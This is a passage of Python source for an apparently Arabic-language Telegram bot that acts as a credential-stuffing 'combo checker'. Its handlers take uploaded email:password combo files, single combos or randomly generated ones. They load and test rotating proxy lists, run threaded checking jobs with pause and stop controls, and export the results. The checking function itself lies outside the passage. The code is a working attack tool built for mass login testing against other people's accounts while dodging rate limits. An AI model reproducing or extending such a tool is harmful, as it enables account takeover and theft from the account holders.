    elif data == "proxy_upload":
        set_state(chat_id, "await_proxy")
        edit("🌐 ارفع ملف البروكسيات الآن (‎.txt‎)\n\n"
             "<code>ip:port</code> أو <code>ip:port:user:pass</code>", back_menu())

    elif data == "proxy_clear":
        global PROXY_POOL
        with PROXY_LOCK:
            PROXY_POOL = []
            PROXY_BAD.clear()
            PROXY_INUSE.clear()
        edit("🗑 تم مسح البروكسيات.\n\n" + proxy_text(), proxy_menu())

    elif data == "proxy_test":
        if not PROXY_POOL:
            edit("⚠️ ما فيه بروكسيات محمّلة.", proxy_menu())
            return
        edit("🧪 جاري اختبار %d بروكسي… (ثواني)" % len(PROXY_POOL), proxy_menu())
        threading.Thread(target=_run_proxy_test, args=(chat_id,), daemon=True).start()

    elif data == "stats":
        job = get_job(chat_id)
        if job:
            edit(progress_text(job), running_menu())
        else:
            edit(stats_text(chat_id), back_menu())

    elif data == "export":
        send_export(chat_id)

    elif data == "refresh":
        job = get_job(chat_id)
        if job:
            edit(progress_text(job), running_menu())
        else:
            edit("ما فيه فحص شغّال حالياً.", main_menu())

    elif data == "pause":
        job = get_job(chat_id)
        if not job:
            edit("ما فيه فحص شغّال حالياً.", main_menu())
            return
        job.pause.set()
        edit(progress_text(job), running_menu())

    elif data == "resume":
        job = get_job(chat_id)
        if not job:
            edit("ما فيه فحص شغّال حالياً.", main_menu())
            return
        job.pause.clear()
        edit(progress_text(job), running_menu())

    elif data == "stop":
        job = get_job(chat_id)
        if not job:
            edit("ما فيه فحص شغّال حالياً.", main_menu())
            return
        job.stop.set()
        job.pause.clear()
        edit("⏹ جاري الإيقاف… بيكمّل الكومبو الحالي وبعدها يوقف.", back_menu())

    elif data == "dev":
        edit("👨‍💻 <b>المطور</b>\n\n@%s" % DEV_USERNAME, back_menu())

    elif data == "channel":
        edit("📢 <b>القناة</b>\n\n%s" % CHANNEL_URL, back_menu())


def _run_proxy_test(chat_id):
    rows = []
    try:
        with ThreadPoolExecutor(max_workers=min(30, max(1, len(PROXY_POOL)))) as ex:
            for p, ok in ex.map(test_one_proxy, list(PROXY_POOL)):
                rows.append((p, ok))
    except Exception:
        pass
    alive = [p for p, ok in rows if ok]
    dead = [p for p, ok in rows if not ok]
    with PROXY_LOCK:
        for p in dead:
            PROXY_BAD.add(p)
        for p in alive:
            PROXY_BAD.discard(p)
    text = ("🧪 <b>نتيجة اختبار البروكسيات</b>\n\n"
            "✅ <b>شغّالة:</b> %d\n⛔ <b>ميتة:</b> %d\n\n"
            "تم استبعاد الميتة من الفحص القادم.") % (len(alive), len(dead))
    try:
        bot.send_message(chat_id, text, reply_markup=proxy_menu())
    except Exception:
        pass


def send_export(chat_id):
    if not os.path.exists(RESULTS_FILE) or os.path.getsize(RESULTS_FILE) == 0:
        bot.send_message(chat_id, "📭 ما فيه نتائج محفوظة لحد الآن.", reply_markup=back_menu())
        return
    try:
        with open(RESULTS_FILE, "rb") as f:
            bot.send_document(chat_id, f, caption="📤 نتائج الفحص — %d بايت"
                              % os.path.getsize(RESULTS_FILE))
    except Exception as e:
        bot.send_message(chat_id, "❌ تعذّر إرسال الملف: %s" % esc(str(e)[:100]))


# ============================================================
#  الرسائل النصية والملفات
# ============================================================
@bot.message_handler(content_types=["document"])
def on_document(message):
    if not allowed(message.from_user.id):
        return
    chat_id = message.chat.id
    st = get_state(chat_id)
    fname = (message.document.file_name or "").lower()

    if st == "await_proxy" or fname.startswith(("proxy", "proxies", "بروكسي")):
        path = download_doc(message)
        if not path:
            return
        try:
            text = open(path, "r", encoding="utf-8", errors="ignore").read()
        except Exception:
            text = ""
        proxies = load_proxies(text)
        if not proxies:
            bot.reply_to(message, "❌ الملف فاضي أو الصيغة غير صحيحة.", reply_markup=proxy_menu())
            return
        with PROXY_LOCK:
            global PROXY_POOL
            PROXY_POOL = proxies
            PROXY_BAD.clear()
            PROXY_INUSE.clear()
        clear_state(chat_id)
        bot.reply_to(message, "✅ تم تحميل %d بروكسي.\n\n%s" % (len(proxies), proxy_text()),
                     reply_markup=proxy_menu())
        return

    path = download_doc(message)
    if not path:
        return
    combos = read_combos_file(path)
    if not combos:
        bot.reply_to(message, "❌ ما لقيت ولا كومبو صالح (لازم كل سطر email:password).",
                     reply_markup=back_menu())
        return
    clear_state(chat_id)
    bot.reply_to(
        message,
        "📦 <b>تم تحميل الملف</b>\n\n"
        "🔢 <b>الكومبوهات الصالحة:</b> %s\n"
        "🧵 <b>الثريدات:</b> %d\n"
        "🌐 <b>البروكسيات:</b> %d\n\n"
        "بدء الفحص الآن…" % (human_int(len(combos)), cfg("threads"), len(PROXY_POOL)),
        reply_markup=back_menu())
    start_job(chat_id, combos, "فحص ملف — %s" % human_int(len(combos)))


@bot.message_handler(commands=["cancel"])
def cmd_cancel(message):
    clear_state(message.chat.id)
    bot.send_message(message.chat.id, "❌ تم الإلغاء.", reply_markup=main_menu())


def gen_combo():
    user = "".join(random.choice(string.ascii_lowercase + string.digits)
                   for _ in range(random.randint(8, 12)))
    dom = random.choice(["gmail.com", "yahoo.com", "outlook.com", "hotmail.com", "icloud.com"])
    pwd = "".join(random.choice(string.ascii_letters + string.digits + "!@#$")
                  for _ in range(random.randint(8, 12)))
    return "%s@%s:%s" % (user, dom, pwd)


@bot.message_handler(content_types=["text"])
def on_text(message):
    if not allowed(message.from_user.id):
        return
    chat_id = message.chat.id
    st = get_state(chat_id)
    txt = (message.text or "").strip()

    if st == "await_single":
        if ":" not in txt:
            bot.reply_to(message, "❌ الصيغة الصح: <code>email:password</code>", reply_markup=back_menu())
            return
        clear_state(chat_id)
        start_job(chat_id, [txt], "فحص فردي")
        return

    if st == "await_auto":
        try:
            n = int(re.sub(r"[^0-9]", "", txt))
        except Exception:
            n = 0
        if n <= 0:
            bot.reply_to(message, "❌ اكتب رقم صحيح (مثال: 100).", reply_markup=back_menu())
            return
        if cfg("max_combos"):
            n = min(n, cfg("max_combos"))
        clear_state(chat_id)
        start_job(chat_id, [gen_combo() for _ in range(n)], "فحص تلقائي — %s" % human_int(n))
        return

    if st == "await_combos":
        bot.reply_to(message, "📁 لازم ترفع الملف كـ Document (‎.txt‎)، مو كنص.",
                     reply_markup=back_menu())
        return

    if txt.startswith("/"):
        bot.send_message(chat_id, "استخدم /start للقائمة.", reply_markup=main_menu())
        return

    bot.send_message(chat_id, "اختر من الأزرار 👇", reply_markup=main_menu())


# ============================================================
#  التشغيل
# ============================================================
if __name__ == "__main__":
    print("البوت شغّال… اضغط Ctrl+C للإيقاف")
    while True:
        try:
            bot.infinity_polling(timeout=60, long_polling_timeout=60)
        except KeyboardInterrupt:
            print("تم الإيقاف")
            break
        except Exception as e:
            print("إعادة اتصال بعد خطأ: %s" % e)
            time.sleep(5)
